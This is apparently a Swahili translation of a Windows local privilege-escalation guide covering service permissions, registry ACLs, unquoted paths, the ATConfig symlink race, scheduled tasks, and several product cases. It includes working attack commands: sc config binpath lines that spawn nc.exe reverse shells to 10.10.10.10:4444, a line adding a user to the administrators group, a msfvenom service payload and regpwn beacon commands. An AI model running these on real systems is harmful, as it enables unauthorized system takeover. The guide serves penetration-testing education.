Kwa huduma iliyopo, [`SERVICE_START` huruhusu kutoa hoja kwa `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); ni tofauti na [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Kagua msimbo au kiolesura kilichoandikwa cha huduma kabla ya kuchukulia ruhusa ya kuianzisha kuwa zaidi ya haki ya kuidhibiti. Ikiwa inatumia hoja iliyochaguliwa na mpigaji kama njia ya kumbukumbu au uhamishaji, hakiki utambulisho wa huduma, mtiririko halisi wa hoja hadi uandishi, vizuizi vya njia, na ruhusa za **faili lililoundwa**. Uandishi kwenye saraka iliyolindwa unaweza kuwa njia ya kupata mamlaka ya juu tu ikiwa kuna kipokezi au kipakiaji kingine chenye mamlaka ya juu kinachokubali faili hilo; kumbukumbu inayoweza kuandikwa au haki ya kuanzisha huduma pekee haitoshi. Uorodheshaji tulivu haupaswi kuanzisha huduma au kuunda faili ya majaribio.

Kwa wakala wa ufuatiliaji wa NSClient++, faili ya `nsclient.ini` inayoweza kusomwa ni **kidokezo cha kukagua usanidi**: huenda ikawa na vitambulisho vya kuingia vya wavuti, huku `boot.ini` ikiweza kuelekeza usanidi kwenye eneo jingine. Kagua akaunti halisi ya huduma, msikilizaji wa WEB na sera ya ufikiaji, na kama jukumu lililothibitishwa linaweza kubadilisha mipangilio au hati za amri. Utekelezaji wenye mamlaka ya juu pia unahitaji `CheckExternalScripts` (au njia nyingine ya utekelezaji iliyowezeshwa), haki inayotumika ya kusajili au kurekebisha amri, na kichochezi kinachoitekeleza chini ya utambulisho wa huduma. Msikilizaji anayopatikana kwenye kiolesura cha loopback pekee bado anaweza kufikiwa na mtumiaji wa ndani, lakini njia ya faili, nenosiri, au msikilizaji pekee havithibitishi haki hizo. Kagua metadata na ruhusa bila kuonyesha siri au kuita API ya wavuti wakati wa uorodheshaji tulivu. Tazama [mpangilio wa faili za NSClient++](https://nsclient.org/docs/concepts/file-layout/), [mwongozo wa usalama wa wavuti na hati za amri](https://nsclient.org/docs/setup/securing/), na [usanidi wa hati za amri za nje](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

Kwa huduma ambayo `ImagePath` yake ni `nssm.exe`, kagua akaunti halisi inayoendesha huduma na thamani yake ya `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application`: [NSSM huhifadhi programu tanzu hapo](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), huku `AppDirectory` ikiwa saraka ya kufanya kazi iliyosanidiwa. Kagua faili inayotekelezeka tanzu na ACL za saraka zake za juu kabla ya kuchukulia ruhusa za kifungashio kuwa ndizo zinazoamua mipaka yote ya huduma. Kiolesura cha ndani cha WCF au SOAP kinachofichuliwa na programu hiyo tanzu ni kidokezo tofauti cha ukaguzi: thibitisha kuwa mtumiaji mwenye mamlaka ya chini anaweza kufikia msikilizaji, operesheni halisi inakubali ingizo lake, na programu tanzu ya huduma hutekeleza operesheni isiyo salama kwa utambulisho wenye mamlaka ya juu. Akaunti ya huduma, URL ya kiolesura, au njia inayoweza kuandikwa pekee havithibitishi kupandisha mamlaka; epuka kuita operesheni za huduma wakati wa uorodheshaji tulivu.

Kwa operesheni maalum ya WCF, fuatilia mfuatano unaodhibitiwa na mpigaji hadi kwenye runspace yoyote ya PowerShell. [`Pipeline.Commands.AddScript` huongeza maandishi ya hati ya amri](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), na [`Pipeline.Invoke` hutekeleza mtiririko wa amri](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). [`netTcpBinding` yenye vitambulisho vya Windows vya usafirishaji](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) huthibitisha utambulisho wa mteja, lakini uidhinishaji wa kuita operesheni hiyo **mahususi** na utambulisho unaotumika wa runspace lazima vikaguliwe kando. Mtiririko kutoka ingizo la mpigaji mwenye mamlaka ya chini hadi `AddScript` chini ya utambulisho wa huduma wenye mamlaka ya juu ni mpaka wa utekelezaji wa msimbo; mlango unaosikiliza, mteja aliyethibitishwa, au mbinu isiyotumika katika mkusanyiko tofauti pekee si uthibitisho. Kagua huduma iliyosambazwa, mkataba, uidhinishaji na mipangilio ya kuiga utambulisho kwa njia tuli bila kuita kiolesura wakati wa uorodheshaji.

Vichochezi vya huduma huruhusu Windows kuanzisha huduma hali fulani zinapotokea (shughuli za bomba lililotajwa/kiolesura cha RPC, matukio ya ETW, upatikanaji wa IP, kifaa kuunganishwa, kuonyeshwa upya kwa GPO, n.k.). Hata bila haki za SERVICE_START, mara nyingi unaweza kuanzisha huduma zenye mamlaka ya juu kwa kuwasha vichochezi vyake. Tazama mbinu za kuorodhesha na kuwasha hapa:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Huduma ya Visual Studio ya kukusanya data za uchunguzi

Usakinishaji wa Visual Studio wenye zana za C/C++ unaweza kujumuisha `VSStandardCollectorService150`, huduma ya uchunguzi iliyosanidiwa kufanya kazi kama `LocalSystem`. [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) ilitumia shindano la junction na kiungo cha object manager ili kuelekeza upya uwekaji upya wa DACL ya huduma. Uongezaji wa kiwango cha haki ulioonyeshwa pia ulihitaji njia inayoweza kutumika ya kurekebisha MSI ya Visual Studio Setup WMI Provider na lengwa lake la `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe`. Kipengele hicho kilirekebishwa Januari 2024.

Kwa uchunguzi wa awali usiohusisha mabadiliko, kagua akaunti na njia ya faili ya programu ya huduma hiyo, hakikisha kama njia ya kikusanyaji cha Setup WMI ipo, na uthibitishe hali ya masasisho ya kipengele kilichosakinishwa. Ingizo la huduma, toleo la bidhaa ya Visual Studio au faili ya kikusanyaji pekee havithibitishi kuwa kifaa kiko katika hatari. Ukaguzi hauhitaji kuwasha huduma au kutekeleza ukarabati.

Pata orodha ya huduma:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>Ruhusa

Unaweza kutumia **sc** kupata maelezo ya huduma

```bash
sc qc <service_name>
```

Inapendekezwa kutumia programu ya **accesschk** kutoka _Sysinternals_ kuangalia kiwango cha chini cha haki kinachohitajika kwa kila huduma.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Inapendekezwa kuangalia kama "Authenticated Users" wanaweza kurekebisha huduma yoyote:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Unaweza kupakua accesschk.exe ya XP hapa](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>Washa huduma

Ukipata hitilafu hii (kwa mfano, kwenye SSDPSRV):

_Hitilafu ya mfumo 1058 imetokea._\
_Huduma haiwezi kuanzishwa, ama kwa sababu imezimwa au kwa sababu hakuna vifaa vilivyowezeshwa vinavyohusishwa nayo._

Unaweza kuiwasha kwa kutumia

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Kumbuka kuwa huduma ya upnphost inategemea SSDPSRV ili kufanya kazi (kwa XP SP1)**

**Njia nyingine ya kutatua** tatizo hili ni kutekeleza:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**Badilisha njia ya faili ya programu ya huduma**

Katika hali ambapo kikundi cha "Authenticated users" kina **SERVICE_ALL_ACCESS** kwenye huduma, inawezekana kubadilisha faili ya programu inayotekelezeka ya huduma. Ili kuibadilisha na kuitekeleza, tumia **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Anzisha huduma upya

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

Unaweza kuongeza kiwango cha haki kupitia ruhusa mbalimbali:

- **SERVICE_CHANGE_CONFIG**: Huruhusu kusanidi upya faili ya programu ya huduma.
- **WRITE_DAC**: Huruhusu kusanidi upya ruhusa, na hivyo kuwezesha kubadilisha usanidi wa huduma.
- **WRITE_OWNER**: Huruhusu kupata umiliki na kubadilisha ruhusa.
- **GENERIC_WRITE**: Hutoa pia uwezo wa kubadilisha usanidi wa huduma.
- **GENERIC_ALL**: Hutoa pia uwezo wa kubadilisha usanidi wa huduma.

Kwa ajili ya kugundua na kutumia vibaya athari hii ya kiusalama, unaweza kutumia _exploit/windows/local/service_permissions_ .

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Ruhusa dhaifu kwenye jozi za huduma

Ikiwa huduma inaendeshwa kama **`LocalSystem`**, **`LocalService`**, **`NetworkService`**, au akaunti ya kikoa yenye mapendeleo, lakini **watumiaji wenye mapendeleo ya chini wanaweza kurekebisha EXE ya huduma au folda yake kuu**, mara nyingi huduma inaweza kutekwa kwa **kubadilisha jozi na kisha kuiwasha upya huduma**.

**Angalia kama unaweza kurekebisha faili jozi linalotekelezwa na huduma** au kama una **ruhusa za kuandika kwenye folda** ambako faili jozi hilo linapatikana ([**Utekaji wa DLL**](dll-hijacking/index.html)).\
Unaweza kupata kila jozi inayoendeshwa na huduma kwa kutumia **wmic** (haipo kwenye system32), na kuangalia ruhusa zako kwa kutumia **icacls**:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Unaweza pia kutumia **sc** na **icacls**:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Tafuta ACL hatari zilizotolewa kwa **`Everyone`**, **`BUILTIN\Users`**, au **`Authenticated Users`**, hasa **`(F)`**, **`(M)`**, au **`(W)`** kwenye faili inayotekelezwa na huduma au kwenye saraka ilipo. Mtiririko wa vitendo wa kutumia vibaya hali hii ni:<sup>[[27]](#references)</sup>

1. Thibitisha akaunti ya huduma na njia ya jozi kwa kutumia `sc qc <service_name>`.
2. Thibitisha kuwa jozi inaweza kuandikwa kwa kutumia `icacls <path>`.
3. Badilisha jozi ya huduma kwa mzigo wa kiushambulizi au jozi halali ya huduma hasidi.
4. Washa upya huduma kwa kutumia `sc stop <service_name> && sc start <service_name>` (au subiri kuwashwa upya kwa mfumo / kichocheo cha huduma).

Ukaguzi otomatiki unaofaa:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Ikiwa huduma hairuhusu mtumiaji wa kawaida kuiwasha upya, angalia kama huanza kiotomatiki mfumo unapowashwa, ina hatua ya hitilafu inayoiwasha tena, au inaweza kuchochewa kwa njia isiyo ya moja kwa moja na programu inayoitumia.

EXE ya huduma inayoweza kuandikwa huenda bado imefungwa na mchakato wake unaoendelea. Ikiwa **huduma ya .NET Framework** ina `<service>.exe.config` ya karibu inayoweza kuandikwa, usanidi ulioharibika unaweza kusababisha CLR ishindwe wakati wa kuwasha upya kunakofuata, na hivyo kuachia EXE kabla ya `Main()` kuendeshwa. Mchakato ukishakamilika, faili ya jozi inaweza kubadilishwa; utekelezaji bado hutegemea kuwashwa kwa huduma baadaye. Hii ni njia mbadala ya [utekaji wa usanidi wa AppDomainManager](dll-hijacking/index.html), unaotumia faili ya usanidi inayoweza kuandikwa bila kubadilisha EXE. Kubadilisha faili ya jozi pia kunahitaji ruhusa ya kuandika kwenye EXE, na faili mbadala inayodhibitiwa inahitaji usanidi halali ili kuanza.<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Ruhusa za kurekebisha sajili ya huduma

Unapaswa kuangalia kama unaweza kurekebisha sajili yoyote ya huduma.\
Unaweza **kuangalia** **ruhusa** zako kwenye **sajili** ya huduma kwa kufanya:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

Jaribio la awali la ruhusa lilielezwa hivi:

Inapaswa kuangaliwa kama **Authenticated Users** au **NT AUTHORITY\INTERACTIVE** wana ruhusa za `FullControl`. Ikiwa ndivyo, jozi inayoendeshwa na huduma inaweza kubadilishwa.

Kagua kama **Authenticated Users** au **NT AUTHORITY\INTERACTIVE** wana ruhusa za usajili zinazowezesha kuandika kwenye ufunguo fulani wa huduma. Ingizo la ACL pekee halithibitishi ufikiaji halisi: ingizo za kukataa, tokeni ya sasa na ruhusa zilizorithiwa ni muhimu. Haki za ufunguo wa usajili ni tofauti na haki za kitu cha huduma cha `SERVICE_CHANGE_CONFIG` na `SERVICE_START`. Kuongeza mamlaka pia kunahitaji sehemu inayoweza kutumika ya usanidi wa huduma, njia ya kuwasha huduma, na utambulisho wa huduma wenye mamlaka ya juu zaidi. Tazama [haki za ufunguo wa usajili](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) na [marejeo ya haki za ufikiaji wa huduma](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) ya Microsoft.

Kubadilisha njia ya jozi inayotekelezwa:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Mashindano ya kiungo cha ishara cha usajili hadi kuandika thamani yoyote ya HKLM (ATConfig)

Baadhi ya vipengele vya Ufikivu vya Windows huunda funguo za **ATConfig** za kila mtumiaji ambazo baadaye hunakiliwa na mchakato wa **SYSTEM** hadi kwenye ufunguo wa kipindi cha HKLM. **Mashindano ya kiungo cha ishara** cha usajili yanaweza kuelekeza uandishi huo wenye mamlaka ya juu hadi **njia yoyote ya HKLM**, na kutoa uwezo wa **kuandika thamani** yoyote ya HKLM.<sup>[[18]](#references)</sup>

Maeneo ya funguo (mfano: Kibodi ya Skrini `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` huorodhesha vipengele vya ufikivu vilivyosakinishwa.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` huhifadhi usanidi unaodhibitiwa na mtumiaji.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` huundwa wakati wa kuingia/kubadilisha hadi eneo-kazi salama na mtumiaji anaweza kuiandikia.

Mtiririko wa matumizi mabaya (CVE-2026-24291 / ATConfig):

1. Jaza thamani ya **HKCU ATConfig** unayotaka iandikwe na SYSTEM.
2. Anzisha unakili wa eneo-kazi salama (kwa mfano, **LockWorkstation**), unaoanzisha mtiririko wa wakala wa AT.
3. **Shinda mashindano** kwa kuweka **oplock** kwenye `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`; oplock inapoanzishwa, badilisha ufunguo wa **HKLM Session ATConfig** uwe **kiungo cha usajili** kinachoelekeza kwenye lengwa lililolindwa la HKLM.
4. SYSTEM huandika thamani iliyochaguliwa na mshambuliaji kwenye njia ya HKLM iliyoelekezwa upya.

Baada ya kupata uwezo wa kuandika thamani yoyote ya HKLM, tumia hilo kupata LPE kwa kubatilisha thamani za usanidi wa huduma:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/mstari wa amri)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Chagua huduma ambayo mtumiaji wa kawaida anaweza kuwasha (kwa mfano, **`msiserver`**) kisha uiwashe baada ya kuandika. **Kumbuka:** utekelezaji wa hadharani wa unyonyaji **hufunga kituo cha kazi** kama sehemu ya mashindano.

Zana za mfano (RegPwn BOF / inayojitegemea):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>Ruhusa za AppendData/AddSubdirectory kwenye usajili wa huduma

Ukiwa na ruhusa hii kwenye sajili, inamaanisha **unaweza kuunda sajili ndogo kutoka kwenye hii**. Kwa huduma za Windows, hii **inatosha kutekeleza msimbo wowote:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>Njia za huduma zisizo na alama za kunukuu

Ikiwa njia ya faili inayotekelezeka haijawekwa ndani ya alama za kunukuu, Windows itajaribu kutekeleza kila sehemu inayoishia kabla ya nafasi.

Kwa mfano, kwa njia ya `C:\Program Files\Some Folder\Service.exe`, Windows itajaribu kutekeleza:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Orodhesha njia zote za huduma zisizo na alama za kunukuu, ukiondoa zile za huduma zilizojengewa ndani ya Windows:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Unaweza kugundua na kutumia** udhaifu huu kwa kutumia Metasploit: `exploit/windows/local/trusted\_service\_path` Unaweza kuunda faili ya huduma inayotekelezeka kwa mikono kwa kutumia Metasploit:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>Vitendo vya urejeshaji

Windows inawaruhusu watumiaji kubainisha hatua zitakazochukuliwa huduma ikishindwa. Kipengele hiki kinaweza kusanidiwa kuelekeza kwenye faili inayotekelezeka. Ikiwa faili hiyo inaweza kubadilishwa, huenda ikawezekana kupandisha kiwango cha ruhusa. Maelezo zaidi yanapatikana kwenye [nyaraka rasmi](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Malengo ya hati za kazi zilizopangwa

Kwa kazi iliyowezeshwa inayoendesha `cmd.exe /c` pamoja na faili ya `.bat` au `.cmd`, kagua hati iliyotajwa kwenye **hoja za kitendo** na pia `cmd.exe`. Hali hiyo hiyo inatumika kwa hoja ya faili iliyoainishwa wazi kwa kifasiri, kama vile PowerShell `-File`. Ikiwa faili ya batch iliyopangwa ina mwito halisi wa PowerShell `-File`, kagua pia ACL ya hati inayorejelewa; vigeu, masharti na uunganishaji wa amri za shell vinahitaji kufuatiliwa kwa mikono. Hati au saraka kuu inayoweza kuandikwa na mwitaji ni dalili ya utekelezaji kati ya akaunti tofauti tu ikiwa mtendaji mkuu wa kazi iliyosanidiwa ni tofauti na mwitaji na kazi hiyo kwa kweli inafikia kitendo hicho. ACL inayoruhusu kuongeza pekee inaweza kuwa muhimu kwa hati, lakini `exit` ya awali au mtiririko mwingine wa udhibiti unaweza kufanya mistari iliyoongezwa isifikiwe. Thibitisha ACL zinazotumika, [muktadha wa utekelezaji wa kazi](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), saraka ya kufanya kazi, kichochezi na sera ya udhibiti wa programu kabla ya kudai kuwa kuna upandishaji wa ruhusa. Uorodheshaji haupaswi kurekebisha hati wala kuanzisha kazi.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Mitiririko yenye majina kwenye faili zinazoweza kufikiwa

Kwenye NTFS, faili inayosomeka inaweza kuwa na mtiririko wenye jina `:$DATA` ambao maudhui yake hayaonyeshwi katika uorodheshaji wa kawaida wa saraka. Kwa seti ndogo na husika ya nakala rudufu au faili za usanidi zinazoweza kufikiwa, kagua **majina na ukubwa** wa mitiririko kabla ya kufungua maudhui yoyote; Windows huifichua kupitia [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams), na PowerShell kupitia [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item). Jina la mtiririko linalodokeza kuwa na siri ni dalili tu. Kagua ruhusa halisi ya kusoma faili, kama mfumo wa faili unaunga mkono mitiririko, kama mtiririko una vitambulisho vinavyoweza kutumika, na akaunti ambayo vitambulisho hivyo huithibitishia kwa kweli. Epuka kuchanganua mitiririko kwa kujirudia na kuchapisha maudhui ya mitiririko wakati wa uorodheshaji wa kawaida.

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Ingizo saidizi zilizopangwa za Windows Driver Kit

Windows Driver Kit ya hiari inajumuisha `StandaloneRunner.exe`, ambayo inaweza kutumia `command.txt`, `reboot.rsf`, na faili ya mradi ya `working\rsf.rsf` kutoka kwenye saraka yake ya uendeshaji. Kazi iliyoratibiwa au huduma inayoanzisha kisadizi hiki kwa akaunti yenye mapendeleo inaweza kugeuza ruhusa ya kuandika kwa kiwango cha chini kwenye ingizo hizo kuwa utekelezaji wa amri katika muktadha wa akaunti hiyo, hata kama faili ya kisadizi inayotekelezeka yenyewe imelindwa. Thibitisha mtumiaji wa upendeleo anayelitumia na kwamba faili **zote mbili** saidizi zinaweza kuundwa au kurekebishwa; kugundua kisadizi pekee hakutoshi.

Kwa kazi iliyoratibiwa, kagua [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) ya kitendo chake na ACL za njia mbili za faili saidizi. Ikiwa kazi haijabainisha saraka ya kufanya kazi, saraka ya faili inayotekelezeka ni kidokezo tu cha kuthibitisha, si uthibitisho wa mahali kazi inaposoma ingizo zake. Sharti la faili ya mradi inayofanyia kazi lazima pia litimizwe. Kagua principal halisi ya kazi badala ya kudhani inaendeshwa kama SYSTEM.

## <span class="translation-source-anchor" id="applications"></span>Programu

### <span class="translation-source-anchor" id="installed-applications"></span>Programu Zilizosakinishwa

Kagua **ruhusa za faili zinazotekelezeka** (huenda unaweza kubadilisha mojawapo na kuongeza mapendeleo) na za **folda** ([Utekaji wa DLL](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Njia ya urekebishaji ya wakala wa Checkmk wa Windows

[CVE-2024-0670](https://checkmk.com/werk/16361) huathiri mawakala wa zamani wa Checkmk wa Windows walioandika faili za amri katika `C:\Windows\Temp` kisha kutekeleza faili iliyokuwapo na iliyolindwa dhidi ya kuandikwa wakati ubadilishaji uliposhindikana. Mtoa huduma alirekebisha tatizo katika 2.1.0p40, 2.2.0p23, 2.3.0b1, na 2.4.0b1. Kagua kiwango kamili cha viraka vilivyosakinishwa na iwapo operesheni ya wakala iliyoathiriwa inaweza kutekelezwa; lebo ya tawi pekee kama `2.1` haiwezi kuthibitisha kuwepo kwa hatari. Uhesabuji unaweza kukagua toleo, hali ya huduma, na ruhusa za Temp bila kuunda faili au kuwasha amri za wakala.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>Ukaguzi wa huduma ya SAML ya ADSelfService Plus

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) iliathiri ADSelfService Plus build 6210 na za awali; mtoa huduma aliirekebisha katika build 6211. Inahusika tu ikiwa SAML SSO **imewezeshwa au iliwahi kuwezeshwa** . Kwa hiyo, ingizo la bidhaa iliyosakinishwa au njia ya huduma ni kidokezo tu, si uamuzi wa kuwepo kwa hatari: thibitisha build halisi, historia ya usanidi wa SAML, ufikikaji wa huduma kupitia mtandao, na akaunti inayoendesha huduma hiyo. Utekelezaji wa msimbo kupitia huduma hurithi mapendeleo ya akaunti hiyo; utekelezaji wa SYSTEM huhitaji tukio linaloendeshwa na SYSTEM. Faili `OfflineBackup_*.ezip` inayosomeka katika saraka ya Hifadhi Nakala ya bidhaa ni kidokezo tofauti cha hifadhi rudufu iliyosimbwa kwa njia fiche, si ushahidi wa kitambulisho kinachoweza kutumika au dosari hii ya SAML. Rekodi njia yake na haki za ufikiaji bila kuifungua wakati wa uhesabuji wa kawaida.

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Mipaka ya akaunti ya kikoa na kidhibiti cha Jenkins

Kwenye kidhibiti cha Jenkins cha Windows, tofautisha ruhusa ya kuunda au kusanidi kazi na ruhusa ya kuianzisha: [Jenkins inaeleza hizi kama haki tofauti za `Job/Create`, `Job/Configure`, na `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). Ratiba iliyosanidiwa au kichochezi cha mbali kinaweza kutoa njia nyingine ya kuendesha build, lakini thibitisha kuwa imewezeshwa na kwamba build inaendeshwa kweli. Utekelezaji hutumia utambulisho wa kidhibiti au wakala aliyechaguliwa, na kitambulisho kilichohifadhiwa kinaweza kutumika tu ikiwa kazi inaweza kufikia wigo wake. Kando na hilo, kagua ufikiaji wa metadata ya `JENKINS_HOME`: Jenkins huhifadhi taarifa za kitambulisho na funguo za usimbaji katika `credentials.xml`, `secrets/hudson.util.Secret`, na `secrets/master.key` ([hifadhi ya siri ya Jenkins](https://www.jenkins.io/doc/developer/security/secrets/)). Kuwepo kwao pekee hakufichui nenosiri; thibitisha **ufikiaji wa kusoma faili zinazohitajika** na njia tofauti ya kutumia tena akaunti bila kuchapisha siri kwenye matokeo yanayoshirikiwa. Ikiwa akaunti hiyo ina ruhusa ya kuandika `scriptPath` ya kitu cha mtumiaji wa AD, thibitisha kuwa njia ya hati inaweza kuandikwa na kwamba kuna mtumiaji halisi anayeingia au mchakato ulioratibiwa unaotumia akaunti ya mtumiaji lengwa kabla ya kuichukulia kama utekelezaji kati ya watumiaji. Udhibiti zaidi wa vikundi unahitaji uthibitishaji tofauti wa ruhusa zinazotumika za AD.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Utambulisho wa wakala binafsi wa Azure Pipelines

Kwa mradi wa Azure DevOps Server au Azure Pipelines, tofautisha ruhusa ya **kuunda au kuhariri** pipeline na ruhusa ya **kuipanga kwenye foleni** na kutumia kundi la mawakala lililochaguliwa; [Microsoft inaeleza](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) ruhusa za pipeline na [uidhinishaji wa kundi](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops) kama mambo tofauti. Ikiwa akaunti yenye mapendeleo machache inaweza kuwasilisha hatua ya hati na kuendesha pipeline hiyo kwenye wakala wa Windows unaojipangia, hatua hiyo hutekelezwa kwa kutumia [akaunti ya mfumo wa uendeshaji iliyosanidiwa kwa wakala](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Thibitisha pipeline halisi, vizuizi vya tawi/rasilimali, kundi lililoidhinishwa, kazi inayoweza kuendeshwa, na utambulisho wa huduma ya wakala kabla ya kudai kuwa kuna mabadiliko ya ruhusa kati ya watumiaji au hadi SYSTEM. Wakala uliosakinishwa, jukumu la mradi, au ruhusa ya kuandika kwenye hazina pekee ni dalili tu; kagua ruhusa na metadata ya huduma ya ndani bila kuanzisha build wakati wa uchunguzi usioingilia mfumo.

